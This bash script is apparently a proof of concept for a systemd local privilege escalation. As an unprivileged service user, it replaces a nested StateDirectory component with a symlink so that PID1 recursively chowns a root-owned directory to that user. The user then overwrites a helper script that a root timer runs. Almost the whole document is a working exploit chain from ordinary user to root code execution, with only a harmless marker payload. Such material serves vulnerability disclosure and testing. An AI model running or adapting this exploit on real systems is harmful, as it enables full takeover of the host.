#!/bin/bash
# End-to-end: unprivileged service user -> root code execution via the nested StateDirectory symlink LPE.
set -u
systemctl stop root-helper.timer 2>/dev/null || true
rm -rf /var/lib/execdir-nested-mid /opt/rootsvc /tmp/root-ran.txt
# root-owned directory + root-executed helper inside the leaf 'db' component
mkdir -p /opt/rootsvc/db
printf '#!/bin/sh\necho ORIGINAL-HELPER uid=$(id -u) > /tmp/root-ran.txt\n' > /opt/rootsvc/db/root-helper.sh
chmod 0755 /opt/rootsvc/db/root-helper.sh
chown -R root:root /opt/rootsvc
cat > /etc/systemd/system/root-helper.service <<'UNIT'
[Unit]
Description=root helper (simulates any root-executed script)
[Service]
Type=oneshot
ExecStart=/opt/rootsvc/db/root-helper.sh
UNIT
cat > /etc/systemd/system/root-helper.timer <<'UNIT'
[Unit]
Description=run root helper every 3s
[Timer]
OnBootSec=1s
OnUnitActiveSec=3s
AccuracySec=1s
Unit=root-helper.service
[Install]
WantedBy=timers.target
UNIT
systemctl daemon-reload
systemctl start root-helper.timer
sleep 4
echo "== before: root helper output / ownership"
cat /tmp/root-ran.txt; ls -l /opt/rootsvc/db/root-helper.sh

echo "== first nested-dir run (creates dirs owned by testuser)"
systemd-run --wait -p User=testuser -p Group=testuser -p "StateDirectory=execdir-nested-mid execdir-nested-mid/data/db" /bin/true

echo "== testuser replaces intermediate component 'data' with symlink to root-owned /opt/rootsvc"
runuser -u testuser -- bash -c 'mv /var/lib/execdir-nested-mid/data /var/lib/execdir-nested-mid/data.old && ln -s /opt/rootsvc /var/lib/execdir-nested-mid/data'

echo "== unit starts again (restart): PID1 follows the symlink and recursive-chowns /opt/rootsvc/db to testuser"
systemd-run --wait --unit=test-execdir-rootexec.service -p User=testuser -p Group=testuser -p "StateDirectory=execdir-nested-mid execdir-nested-mid/data/db" /bin/true
ls -ld /opt/rootsvc/db; ls -l /opt/rootsvc/db/root-helper.sh

echo "== testuser overwrites the root-executed helper"
runuser -u testuser -- bash -c 'cat > /opt/rootsvc/db/root-helper.sh <<H
#!/bin/sh
echo "ROOT-COMPROMISED: helper now runs attacker code as uid=\$(id -u) user=\$(id -un)" > /tmp/root-ran.txt
H
chmod 0755 /opt/rootsvc/db/root-helper.sh'

echo "== waiting for root's timer to execute the overwritten helper..."
for i in $(seq 1 12); do sleep 1; grep -q ROOT-COMPROMISED /tmp/root-ran.txt 2>/dev/null && break; done
echo "== after: root helper output (written by a root process)"
cat /tmp/root-ran.txt
